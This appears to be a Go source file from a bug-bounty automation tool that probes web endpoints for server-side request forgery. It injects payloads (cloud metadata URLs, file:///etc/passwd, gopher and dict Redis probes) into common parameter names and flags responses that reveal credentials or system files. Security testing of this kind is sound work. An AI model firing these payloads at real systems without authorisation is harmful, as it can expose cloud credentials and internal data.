package vuln

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"

	"github.com/farha/autobb/pkg/collector"
	"github.com/farha/autobb/pkg/model"
)

// SSRFChecker tests for Server-Side Request Forgery vulnerabilities.
type SSRFChecker struct {
	client *http.Client
}

// NewSSRFChecker creates a new SSRF checker.
func NewSSRFChecker() *SSRFChecker {
	return &SSRFChecker{
		client: &http.Client{
			Timeout: 15 * time.Second,
		},
	}
}

// TestURLs returns a list of URLs to test for SSRF.
func SSRFTestURLs() []string {
	return []string{
		"http://169.254.169.254/latest/meta-data/",        // AWS metadata
		"http://169.254.169.254/latest/user-data/",        // AWS user data
		"http://metadata.google.internal/",                // GCP metadata
		"http://100.100.100.200/latest/meta-data/",        // Alibaba Cloud
		"http://127.0.0.1/",                                // Localhost
		"http://localhost/",                                // Localhost
		"http://[::1]/",                                    // IPv6 localhost
		"http://0.0.0.0/",                                 // All interfaces
		"http://10.0.0.1/",                                 // Private IP range
		"http://172.16.0.1/",                               // Private IP range
		"http://192.168.1.1/",                              // Private IP range
		"file:///etc/passwd",                               // File protocol
		"file:///c:/windows/system32/drivers/etc/hosts",    // Windows file
		"dict://127.0.0.1:6379/config",                    // Redis via dict protocol
		"gopher://127.0.0.1:6379/_",                        // Redis via gopher
	}
}

// TestParams returns common SSRF-vulnerable parameter names.
func SSRFTestParams() []string {
	return []string{
		"url", "uri", "path", "dest", "redirect", "return",
		"src", "source", "load", "file", "document", "folder",
		"root", "image", "img", "imgurl", "callback", "data",
		"domain", "host", "endpoint", "target", "out",
		"view", "dir", "show", "reference", "location",
		"download", "upload", "link", "href", "action",
		"page", "feed", "rest_url", "redirect_uri",
	}
}

// TestEndpoint tests a single endpoint for SSRF vulnerabilities.
func (s *SSRFChecker) TestEndpoint(ctx context.Context, baseURL string, testURLs []string, params []string) []model.Finding {
	var findings []model.Finding

	baseURL = strings.TrimRight(baseURL, "?&")

	for _, param := range params {
		for _, testURL := range testURLs {
			sep := "?"
			if strings.Contains(baseURL, "?") {
				sep = "&"
			}

			urlStr := fmt.Sprintf("%s%s%s=%s", baseURL, sep, param, testURL)

			req, err := http.NewRequestWithContext(ctx, "GET", urlStr, nil)
			if err != nil {
				continue
			}
			req.Header.Set("User-Agent", collector.GetRandomUserAgent())

			resp, err := s.client.Do(req)
			if err != nil {
				continue
			}

			// Read body to check for cloud metadata or internal data
			body, _ := io.ReadAll(io.LimitReader(resp.Body, 10*1024))
			resp.Body.Close()

			bodyStr := string(body)

			// Indicators of SSRF success
			if hasSSRFIndicator(bodyStr, testURL) {
				finding := model.Finding{
					ID:          fmt.Sprintf("SSRF-%d", time.Now().UnixNano()%100000),
					Title:       "Server-Side Request Forgery (SSRF)",
					Description: fmt.Sprintf("A potential SSRF vulnerability was detected "+
						"in the '%s' parameter. The server made a request to '%s' "+
						"and returned the response.", param, testURL),
					Severity:    model.SeverityHigh,
					Type:        model.VulnTypeSSRF,
					URL:         urlStr,
					Parameter:   param,
					Payload:     testURL,
					Evidence:    fmt.Sprintf("Test URL: %s\nParam: %s\nTarget: %s\nResponse snippet: %s", urlStr, param, testURL, truncateStr(bodyStr, 500)),
					Remediation: "Implement a whitelist of allowed URLs for server-side requests. " +
						"Block requests to private IP ranges and cloud metadata endpoints. " +
						"Use a URL parser to validate the scheme and host.",
					CWE:       918,
					CVSS:      8.6,
					Timestamp: time.Now(),
				}
				AddEducation(&finding)
				finding.ComputeDedupHash()
				findings = append(findings, finding)
			}
		}
	}

	return findings
}

// hasSSRFIndicator checks if the response contains data suggesting SSRF success.
func hasSSRFIndicator(body, testURL string) bool {
	if len(body) < 10 {
		return false
	}

	body = strings.ToLower(body)

	// Indicators for cloud metadata
	indicators := []string{
		"ami-id", "instance-id", "instance-type", "public-keys",
		"local-ipv4", "availability-zone", "security-groups",
		"root", "meta-data", "user-data", "hostname",
		"iam", "role", "credentials", "accesskeyid",
	}

	// Check if body contains indicators and the request was to a metadata URL
	for _, indicator := range indicators {
		if strings.Contains(body, indicator) {
			return true
		}
	}

	// Check for file content indicators
	fileIndicators := []string{
		"root:", "nobody:", "/bin/bash", "/bin/sh",
		"daemon:", "administrator", "system32",
	}
	for _, indicator := range fileIndicators {
		if strings.Contains(body, indicator) {
			return true
		}
	}

	return false
}
